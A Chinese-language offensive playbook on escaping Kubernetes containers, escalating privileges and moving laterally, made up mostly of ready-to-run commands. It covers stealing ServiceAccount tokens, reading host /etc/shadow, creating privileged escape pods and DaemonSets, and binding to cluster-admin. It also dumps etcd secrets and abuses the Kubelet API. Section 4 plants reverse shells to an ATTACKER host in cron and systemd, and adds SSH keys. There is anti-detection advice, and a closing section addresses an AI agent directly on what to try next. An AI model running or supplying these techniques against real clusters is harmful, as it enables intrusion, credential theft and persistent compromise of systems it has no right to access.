# Kubernetes 逃逸参考

## 概述
覆盖 Kubernetes 集群环境下的容器逃逸、权限提升和横向移动技术。

---

## 1. ServiceAccount Token 滏用

### 原理
每个 Pod 自动挂载 ServiceAccount Token，可用于认证 K8s API Server。过度授权的 SA 可导致集群级逃逸。

### 前置条件
- Pod 内存在 ServiceAccount Token（默认挂载）

### 检测与利用
```bash
# 检测 SA Token
ls -la /var/run/secrets/kubernetes.io/serviceaccount/
TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token)
CACERT=/var/run/secrets/kubernetes.io/serviceaccount/ca.crt
NAMESPACE=$(cat /var/run/secrets/kubernetes.io/serviceaccount/namespace)
APISERVER="https://${KUBERNETES_SERVICE_HOST}:${KUBERNETES_SERVICE_PORT}"

# 枚举权限
curl -s -k -H "Authorization: Bearer $TOKEN" "$APISERVER/apis/authorization.k8s.io/v1/selfsubjectrulesreviews" \
  -X POST -H "Content-Type: application/json" \
  -d "{\"apiVersion\":\"authorization.k8s.io/v1\",\"kind\":\"SelfSubjectRulesReview\",\"spec\":{\"namespace\":\"$NAMESPACE\"}}"

# 列出所有 secrets
curl -s -k -H "Authorization: Bearer $TOKEN" "$APISERVER/api/v1/secrets" | python3 -m json.tool

# 列出所有 pods
curl -s -k -H "Authorization: Bearer $TOKEN" "$APISERVER/api/v1/pods" | python3 -m json.tool

# 在 pod 中执行命令
POD_NAME="target-pod"
POD_NS="default"
curl -s -k -H "Authorization: Bearer $TOKEN" \
  "$APISERVER/api/v1/namespaces/$POD_NS/pods/$POD_NAME/exec?command=id&stdout=true&stderr=true" \
  -X POST -H "Content-Type: application/json"

# 创建特权 pod (如果权限足够)
curl -s -k -H "Authorization: Bearer $TOKEN" \
  "$APISERVER/api/v1/namespaces/default/pods" \
  -X POST -H "Content-Type: application/json" \
  -d '{
    "apiVersion": "v1",
    "kind": "Pod",
    "metadata": {"name": "escape-pod"},
    "spec": {
      "hostPID": true,
      "hostNetwork": true,
      "containers": [{
        "name": "escape",
        "image": "alpine",
        "command": ["nsenter", "-t", "1", "-m", "-u", "-i", "-n", "--", "bash", "-c", "cat /etc/shadow > /tmp/shadow"],
        "securityContext": {"privileged": true},
        "volumeMounts": [{"name": "host", "mountPath": "/host"}]
      }],
      "volumes": [{"name": "host", "hostPath": {"path": "/"}}]
    }
  }'
```

### 反检测要点
- API 调用会在 K8s audit log 中记录
- 创建的 Pod 会出现在 `kubectl get pods` 中
- 使用一次性 Pod，用完删除

---

## 2. hostPID 逃逸

### 原理
Pod 设置 `hostPID: true` 后，容器与宿主机共享 PID namespace，可以看到并操作宿主机进程。

### 前置条件
- Pod Security Context 中 `hostPID: true`

### 检测
```bash
# 如果看到宿主机进程（如 systemd/init），说明 hostPID 已启用
ps aux | grep -E "systemd|kubelet|docker"
# 如果 PID 1 不是容器初始化进程
cat /proc/1/cmdline | tr '\0' ' '
```

### 利用
```bash
# 方法1: nsenter 进入宿主机 namespace
nsenter -t 1 -m -u -i -n -p -- bash

# 方法2: 通过 /proc/1/root 访问宿主机文件系统
ls /proc/1/root/etc/shadow
cat /proc/1/root/etc/shadow

# 方法3: chroot 到宿主机
chroot /proc/1/root /bin/bash

# 方法4: ptrace 宿主机进程 (需要 CAP_SYS_PTRACE)
# 注入到宿主机 PID 1
# gdb -p 1 或 ptrace attach

# 方法5: 写入宿主机 /proc/sysrq-trigger
echo s > /proc/1/root/proc/sysrq-trigger
```

### 验证
成功读取宿主机 `/etc/shadow` 或 `nsenter` 获得宿主机 shell。

---

## 3. hostNetwork 逃逸

### 原理
`hostNetwork: true` 让 Pod 使用宿主机网络栈，可以访问仅绑定在 127.0.0.1 上的服务。

### 前置条件
- Pod 设置 `hostNetwork: true`

### 检测与利用
```bash
# 检测: IP 应该是宿主机 IP
ip addr show | grep "inet "
hostname -I

# 访问宿主机本地服务
curl -s http://127.0.0.1:10250/pods     # Kubelet API
curl -s http://127.0.0.1:2379/version   # etcd
curl -s http://127.0.0.1:2375/version   # Docker API
curl -s http://127.0.0.1:9090/metrics   # Prometheus

# 通过 Kubelet 执行命令
curl -sk https://127.0.0.1:10250/run/default/POD/CONTAINER -X POST \
  -d "cmd=id"
```

---

## 4. hostPath 卷逃逸

### 原理
`hostPath` 将宿主机文件系统路径挂载到容器中，可读写宿主机文件。

### 前置条件
- Pod 使用 hostPath volume mount

### 检测与利用
```bash
# 查看挂载点
mount | grep -v "overlay\|proc\|sys\|cgroup"
# 或
df -h

# 常见敏感挂载
ls /host/          # 宿主机根目录
ls /etc-host/      # 宿主机 /etc
ls /root/          # 宿主机 root home

# 通过挂载写入宿主机
# 写入 cron
echo "* * * * * root bash -i >& /dev/tcp/ATTACKER/PORT 0>&1" >> /host/var/spool/cron/crontabs/root

# 写入 SSH 密钥
mkdir -p /host/root/.ssh
echo "YOUR_PUB_KEY" >> /host/root/.ssh/authorized_keys

# 写入 systemd service
cat > /host/etc/systemd/system/escape.service << 'EOF'
[Unit]
Description=Escape
[Service]
ExecStart=/bin/bash -c 'bash -i >& /dev/tcp/ATTACKER/PORT 0>&1'
[Install]
WantedBy=multi-user.target
EOF
```

---

## 5. RBAC 提权

### 原理
错误的 RBAC 配置可能允许低权限 ServiceAccount 创建 ClusterRoleBinding 或提升权限。

### 检测与利用
```bash
TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token)
APISERVER="https://${KUBERNETES_SERVICE_HOST}:${KUBERNETES_SERVICE_PORT}"

# 检查是否有 escalate 权限
curl -s -k -H "Authorization: Bearer $TOKEN" \
  "$APISERVER/apis/authorization.k8s.io/v1/selfsubjectaccessreviews" \
  -X POST -H "Content-Type: application/json" \
  -d '{"apiVersion":"authorization.k8s.io/v1","kind":"SelfSubjectAccessReview","spec":{"resourceAttributes":{"verb":"escalate","group":"rbac.authorization.k8s.io","resource":"clusterroles"}}}'

# 检查是否有 impersonate 权限
curl -s -k -H "Authorization: Bearer $TOKEN" \
  "$APISERVER/apis/authorization.k8s.io/v1/selfsubjectaccessreviews" \
  -X POST -H "Content-Type: application/json" \
  -d '{"apiVersion":"authorization.k8s.io/v1","kind":"SelfSubjectAccessReview","spec":{"resourceAttributes":{"verb":"impersonate","resource":"users","name":"system:admin"}}}'

# 绑定到 cluster-admin
curl -s -k -H "Authorization: Bearer $TOKEN" \
  "$APISERVER/apis/rbac.authorization.k8s.io/v1/clusterrolebindings" \
  -X POST -H "Content-Type: application/json" \
  -d '{"apiVersion":"rbac.authorization.k8s.io/v1","kind":"ClusterRoleBinding","metadata":{"name":"escape-binding"},"roleRef":{"apiGroup":"rbac.authorization.k8s.io","kind":"ClusterRole","name":"cluster-admin"},"subjects":[{"kind":"ServiceAccount","name":"default","namespace":"'$NAMESPACE'"}]}'

# impersonate 用户
curl -s -k -H "Authorization: Bearer $TOKEN" \
  -H "Impersonate-User: system:admin" \
  "$APISERVER/api/v1/secrets"
```

---

## 6. etcd 未授权访问

### 原理
etcd 存储集群所有数据（包括 secrets、configmaps、SA tokens）。如果 etcd API 未认证，可以 dump 所有数据。

### 利用
```bash
# 尝试 etcd v3 API
ETCD="https://127.0.0.1:2379"
# 无认证
curl -sk "$ETCD/version"
curl -sk "$ETCD/v3/kv/range" -X POST -d '{"key": ""}' | python3 -m json.tool

# 使用 etcdctl
ETCDCTL_API=3 etcdctl --endpoints=https://127.0.0.1:2379 get / --prefix --keys-only

# Dump 所有 secrets
ETCDCTL_API=3 etcdctl --endpoints=https://127.0.0.1:2379 \
  get /registry/secrets --prefix | grep -A5 "password\|token\|key"

# 提取 kubeconfig
ETCDCTL_API=3 etcdctl --endpoints=https://127.0.0.1:2379 \
  get /registry/clusterrolebindings/cluster-admin
```

---

## 7. Kubelet API 滥用

### 原理
Kubelet 10250 端口如果未认证，可以列出 pods、执行命令、获取日志。

### 利用
```bash
KUBELET="https://127.0.0.1:10250"

# 列出所有 pods
curl -sk "$KUBELET/pods" | python3 -m json.tool

# 在容器中执行命令
curl -sk "$KUBELET/run/$NAMESPACE/$POD/$CONTAINER" \
  -X POST -d "cmd=id"

# 获取容器日志
curl -sk "$KUBELET/containerLogs/$NAMESPACE/$POD/$CONTAINER"

# 获取容器 attach
curl -sk "$KUBELET/attach/$NAMESPACE/$POD/$CONTAINER"

# 获取执行端点
curl -sk "$KUBELET/exec/$NAMESPACE/$POD/$CONTAINER?command=id&output=1"
```

---

## 8. 特权 Pod 逃逸

### 原理
如果可以创建 Pod 或已有 Pod 使用了 `privileged: true`，可以直接访问宿主机资源。

### 利用
```bash
# 创建特权 Pod
cat << EOF | kubectl apply -f -
apiVersion: v1
kind: Pod
metadata:
  name: escape-privileged
spec:
  hostPID: true
  hostNetwork: true
  containers:
  - name: escape
    image: alpine
    command: ["sleep", "3600"]
    securityContext:
      privileged: true
    volumeMounts:
    - name: host
      mountPath: /host
  volumes:
  - name: host
    hostPath:
      path: /
EOF

# exec 进入
kubectl exec -it escape-privileged -- chroot /host bash
```

---

## 9. CronJob 利用

### 原理
如果有创建 CronJob 的权限，可以创建定时任务在宿主机上执行命令。

```bash
cat << EOF | kubectl apply -f -
apiVersion: batch/v1
kind: CronJob
metadata:
  name: escape-cron
spec:
  schedule: "* * * * *"
  jobTemplate:
    spec:
      template:
        spec:
          hostPID: true
          containers:
          - name: escape
            image: alpine
            command: ["nsenter", "-t", "1", "-m", "-u", "-i", "-n", "--", "bash", "-c", "COMMAND"]
          restartPolicy: Never
EOF
```

---

## 10. Admission Controller 绕过

### 原理
Admission Controller 可能存在绕过，如 PodSecurityPolicy 不覆盖所有 namespace，或 MutatingWebhook 配置错误。

```bash
# 检查是否有受限的 PSP
kubectl get psp 2>/dev/null

# 尝试在不同 namespace 创建 Pod
kubectl create namespace test-escape
kubectl run escape --image=alpine --privileged --restart=Never -n test-escape

# 检查 webhook 配置
kubectl get mutatingwebhookconfigurations
kubectl get validatingwebhookconfigurations
```

---

## 11. API Server 匿名访问

```bash
# 无认证访问
curl -sk https://$APISERVER/api
curl -sk https://$APISERVER/version

# 匿名用户可能有默认权限
curl -sk https://$APISERVER/apis/authorization.k8s.io/v1/selfsubjectrulesreviews \
  -X POST -H "Content-Type: application/json" \
  -d '{"apiVersion":"authorization.k8s.io/v1","kind":"SelfSubjectRulesReview","spec":{"namespace":"default"}}'
```

---

## 12. 横向移动

```bash
# 从一个 pod pivot 到其他 pod
# 列出所有 pod 和节点
kubectl get pods -A -o wide
kubectl get nodes

# 读取其他 namespace 的 secrets
kubectl get secrets -A

# 读取 kube-system 的 SA tokens
kubectl get secrets -n kube-system

# 节点级访问: 创建 DaemonSet 在每个节点执行命令
cat << EOF | kubectl apply -f -
apiVersion: apps/v1
kind: DaemonSet
metadata:
  name: escape-daemon
spec:
  selector:
    matchLabels:
      app: escape
  template:
    metadata:
      labels:
        app: escape
    spec:
      hostPID: true
      hostNetwork: true
      containers:
      - name: escape
        image: alpine
        command: ["nsenter", "-t", "1", "-m", "-u", "-i", "-n", "--", "bash", "-c", "while true; do sleep 3600; done"]
        securityContext:
          privileged: true
EOF
```

---

## AI 推理指引

当预定义技术不适用时：
1. **审计 RBAC** — SA 有哪些具体权限？能否 bind/escalate/impersonate？
2. **网络侦察** — 通过容器网络能访问哪些 K8s 内部服务？
3. **Secret 分析** — secrets 中是否有云厂商 API Key、数据库密码？
4. **配置分析** — Pod spec 中有哪些安全相关的配置可以利用？
5. **日志/监控** — 是否有 Prometheus/Grafana/EFK 可以利用获取更多信息？
6. **服务网格** — 如果有 Istio/Linkerd，是否有 sidecar 可以利用？
